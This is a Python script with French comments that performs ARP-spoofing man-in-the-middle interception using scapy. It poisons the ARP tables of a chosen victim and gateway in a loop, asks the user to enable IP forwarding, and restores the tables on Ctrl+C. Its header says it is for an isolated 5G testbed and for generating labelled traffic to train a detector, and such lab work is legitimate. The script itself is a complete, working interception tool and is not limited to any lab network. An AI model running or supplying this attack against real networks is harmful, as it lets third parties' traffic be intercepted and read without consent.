#!/usr/bin/env python3
# =============================================================================
#  Scénario Man-in-the-Middle — ARP spoofing (scapy)
#
#  ⚠️  USAGE EN LABORATOIRE ISOLÉ UNIQUEMENT.
#  À exécuter depuis la VM d'audit contre DEUX hôtes de VOTRE propre testbed
#  (p. ex. un UE et la passerelle du cœur) afin d'illustrer l'interception et
#  de générer du trafic MITM à étiqueter pour l'entraînement du détecteur.
#  Toute utilisation sur un réseau tiers sans autorisation est illégale.
#
#  Principe : on empoisonne les tables ARP des deux cibles pour que leur trafic
#  transite par la machine de l'attaquant (qui doit activer l'IP forwarding).
#
#  Prérequis : sudo pip install scapy  ;  sysctl -w net.ipv4.ip_forward=1
#  Usage     : sudo python3 mitm_arp_spoof.py --victim 10.45.0.2 --gateway 10.45.0.1 -i ogstun
# =============================================================================
import argparse
import sys
import time

try:
    from scapy.all import ARP, Ether, send, srp, conf
except ImportError:
    sys.exit("[ERREUR] scapy non installé : sudo pip install scapy")


def mac_of(ip: str, iface: str) -> str:
    """Résout l'adresse MAC d'une IP via une requête ARP."""
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                 timeout=3, iface=iface, verbose=False)
    for _, rcv in ans:
        return rcv[Ether].src
    raise RuntimeError(f"MAC introuvable pour {ip} (hôte éteint ?)")


def poison(target_ip, target_mac, spoof_ip, iface):
    """Dit à `target` que `spoof_ip` est à notre adresse MAC."""
    send(ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip),
         iface=iface, verbose=False)


def restore(ip1, mac1, ip2, mac2, iface):
    """Rétablit les vraies associations ARP en quittant."""
    send(ARP(op=2, pdst=ip1, hwdst=mac1, psrc=ip2, hwsrc=mac2),
         count=5, iface=iface, verbose=False)
    send(ARP(op=2, pdst=ip2, hwdst=mac2, psrc=ip1, hwsrc=mac1),
         count=5, iface=iface, verbose=False)


def main():
    p = argparse.ArgumentParser(description="MITM par ARP spoofing (lab isolé)")
    p.add_argument("--victim", required=True, help="IP de la victime (ex. un UE)")
    p.add_argument("--gateway", required=True, help="IP de la passerelle/cœur")
    p.add_argument("-i", "--iface", required=True, help="Interface (ex. ogstun, eth0)")
    p.add_argument("--interval", type=float, default=2.0, help="Intervalle de réémission (s)")
    args = p.parse_args()

    conf.iface = args.iface
    print("[*] Rappel : activez le forwarding -> sysctl -w net.ipv4.ip_forward=1")
    print(f"[*] Résolution des MAC sur {args.iface}...")
    victim_mac = mac_of(args.victim, args.iface)
    gw_mac = mac_of(args.gateway, args.iface)
    print(f"    victime  {args.victim} -> {victim_mac}")
    print(f"    gateway  {args.gateway} -> {gw_mac}")
    print("[*] Empoisonnement ARP en cours... Ctrl+C pour arrêter et restaurer.")

    try:
        while True:
            poison(args.victim, victim_mac, args.gateway, args.iface)
            poison(args.gateway, gw_mac, args.victim, args.iface)
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("\n[*] Restauration des tables ARP...")
        restore(args.victim, victim_mac, args.gateway, gw_mac, args.iface)
        print("[OK] Tables ARP rétablies. Fin.")


if __name__ == "__main__":
    main()
